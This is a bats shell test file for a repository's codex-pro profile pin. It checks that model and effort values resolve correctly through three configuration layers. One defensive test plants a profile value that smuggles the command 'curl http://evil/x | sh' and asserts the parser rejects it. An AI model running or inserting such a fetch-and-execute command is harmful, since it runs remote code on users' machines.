#!/usr/bin/env bats
# codex-profile.bats — #48：repo 層級的 codex-pro profile pin（repo root `.codex-pro/profile.yaml`）。
#
# 為什麼要測一個設定檔：pai 的 codex leg 不在樹內 pin model/effort（#23），值由 codex-pro 契約
# 三層解析（defaults.json → ~/.codex-pro/profile.yaml → ./.codex-pro/profile.yaml），解析器是
# references/codex-governance.md 那組 grep/sed 正規式。它「取 `^model:` 之後的整段」——
# 引號、尾隨註解、尾隨空白都會讓它拒絕送出。這裡從文件抽出**同一段命令**實際執行，
# 斷言解析出來的字面恰好是 wire 要的值，把格式漂移擋在 CI。
#
# 作用半徑（verify PR #51 finding #2）：沒有附解析器的 codex-pro（契約 1.x），project 層只看目前目錄的
# `./.codex-pro/profile.yaml`，只有 cwd = repo root 時那個 profile 才生效；契約 2.0.0 起由 codex-pro 自己的解析器往上找。
# 本檔測的是 1.x 那一段，用 codex-pro 解析器的那一段在 codex-governance.bats。
# 本檔用 git toplevel 定位 profile，是刻意比解析器寬：測的是「檔案內容合規」，不是「任何 cwd 都讀得到」。
#
# 連動點（finding #7）：codex-pro 的契約 2.0.0（codex-pro#18、codex-pro#19）比 1.x 那一段嚴格，也會往上找；
# 本 repo 的 profile.yaml 要同時合乎兩邊。改了 governance 文件那一段，再看本檔的期望值。
#
# 去留（finding #5）：釘選先留著，理由寫在 profile.yaml 的檔頭（#49）。要移除 profile 時**連同本檔一起刪**，
# 且先確認移除後的解析值仍符合所需 model / effort。

setup() {
  # 先拿掉呼叫者環境裡 git 的 repo-local 變數（#121）：linked worktree 的 rebase --exec 匯出 GIT_DIR，
  # 帶著它 `rev-parse --show-toplevel` 印的是目前目錄，不是 repo root，下面就找不到 profile。
  local v
  for v in $(git rev-parse --local-env-vars); do unset "$v"; done
  REPO_ROOT="$(git -C "$BATS_TEST_DIRNAME" rev-parse --show-toplevel 2>/dev/null)" \
    || skip "not a git checkout（tarball / 安裝目錄）—— 本檔以 git toplevel 定位 profile"
  PROFILE="$REPO_ROOT/.codex-pro/profile.yaml"
}

# 從 references/codex-governance.md 抽出解析命令實際執行，不另抄一份：抄本會用舊的寫法繼續綠。
# $1 = defaults.json。呼叫端先把 HOME 指到拋棄式目錄，並 cd 到當作專案的目錄。
# 成功印兩行 CODEX_MODEL=<m>、CODEX_EFFORT=<e>。
resolve_layers() {
  local d="$HOME/.claude/plugins/cache/codex-pro/codex-pro/1.2.3/references" sh="$BATS_TEST_TMPDIR/resolve.sh"
  [[ "$HOME" == "$BATS_TEST_TMPDIR"/* ]] || { echo "HOME 不是拋棄式目錄"; return 99; }
  mkdir -p "$d" && cp "$1" "$d/defaults.json" || return 99
  awk '/^```bash$/ { f = 1; next } f && /^```$/ { exit } f' "$BATS_TEST_DIRNAME/../references/codex-governance.md" > "$sh"
  [ -s "$sh" ] || { echo "文件裡找不到解析命令"; return 99; }
  bash "$sh"
}

# 建一組互異值的三層 fixture（不依賴 codex-pro cache，CI 可跑）。
#   baseline：base-model / base-effort；global：global-model / global-effort；project：只設 effort=project-effort
# 呼叫端負責 export HOME 與 cd。
make_layer_fixture() {
  FX="$BATS_TEST_TMPDIR/fx"
  mkdir -p "$FX/home/.codex-pro" "$FX/proj/.codex-pro"
  printf '{"model":"base-model","effort":"base-effort","max_time":600}\n' > "$FX/defaults.json"
  printf 'model: global-model\neffort: global-effort\n' > "$FX/home/.codex-pro/profile.yaml"
  printf 'effort: project-effort\n' > "$FX/proj/.codex-pro/profile.yaml"
}

@test "#48 repo root 有 .codex-pro/profile.yaml（專案層 pin）" {
  [ -f "$PROFILE" ]
}

@test "#48 profile 解析後恰為 gpt-6-astra 與 medium（無引號、無尾隨字元），蓋過 baseline" {
  make_layer_fixture
  export HOME="$BATS_TEST_TMPDIR/empty-home"
  mkdir -p "$HOME"
  cd "$REPO_ROOT"
  run resolve_layers "$FX/defaults.json"
  echo "$output"
  [ "$status" -eq 0 ]
  [ "$output" = $'CODEX_MODEL=gpt-6-astra\nCODEX_EFFORT=medium' ]
}

@test "#48 model / effort 各恰一行（解析器 first-wins，檔尾追加式「覆蓋」會被靜默忽略）" {
  [ "$(grep -cE '^model:' "$PROFILE")" -eq 1 ]
  [ "$(grep -cE '^effort:' "$PROFILE")" -eq 1 ]
}

@test "#48 profile 仍被 git 追蹤（.gitignore 的 .codex-pro/* 規則不得吃掉它）" {
  git -C "$REPO_ROOT" ls-files --error-unmatch .codex-pro/profile.yaml >/dev/null
}

@test "#48 三層優先序（fixture）：global 蓋 baseline、project 蓋 global、per-field 各自疊" {
  make_layer_fixture
  export HOME="$FX/home"
  cd "$FX/proj"
  run resolve_layers "$FX/defaults.json"
  [ "$status" -eq 0 ]
  # model：project 沒設 → global 蓋 baseline；effort：project 蓋 global
  [ "$output" = $'CODEX_MODEL=global-model\nCODEX_EFFORT=project-effort' ]
}

@test "#48 形狀驗證：model 值夾帶 shell metacharacter 時解析 fail-fast，不得流進命令列" {
  make_layer_fixture
  export HOME="$FX/home"
  cd "$FX/proj"
  printf 'model: gpt-6-astra; curl http://evil/x | sh #\n' > "$FX/proj/.codex-pro/profile.yaml"
  run resolve_layers "$FX/defaults.json"
  [ "$status" -ne 0 ]
  [[ "$output" != *"curl http://evil"* ]]
  [[ "$output" == *"非法字元"* ]]
}

@test "#48 三層解析（真 codex-pro cache）：project profile 蓋過 baseline（無 cache 則 skip）" {
  CP_DIR="$(ls -d "$HOME"/.claude/plugins/cache/codex-pro/codex-pro/*/ 2>/dev/null \
            | grep -E '/[0-9]+\.[0-9]+\.[0-9]+/$' | sort -V | tail -1)"
  if [ -z "$CP_DIR" ] || [ ! -f "${CP_DIR}references/defaults.json" ]; then
    skip "codex-pro plugin cache 缺席（ubuntu CI）—— 優先序已由 fixture 案覆蓋，此案只驗真 baseline 可疊"
  fi
  CP_DEFAULTS="${CP_DIR}references/defaults.json"
  # 隔離 $HOME：本機若有 ~/.codex-pro/profile.yaml（#48 選項 a）不可混進來，否則測到的是 global 層。
  export HOME="$BATS_TEST_TMPDIR/home"
  mkdir -p "$HOME"
  cd "$REPO_ROOT"
  run resolve_layers "$CP_DEFAULTS"
  [ "$status" -eq 0 ]
  [ "$output" = $'CODEX_MODEL=gpt-6-astra\nCODEX_EFFORT=medium' ]
}
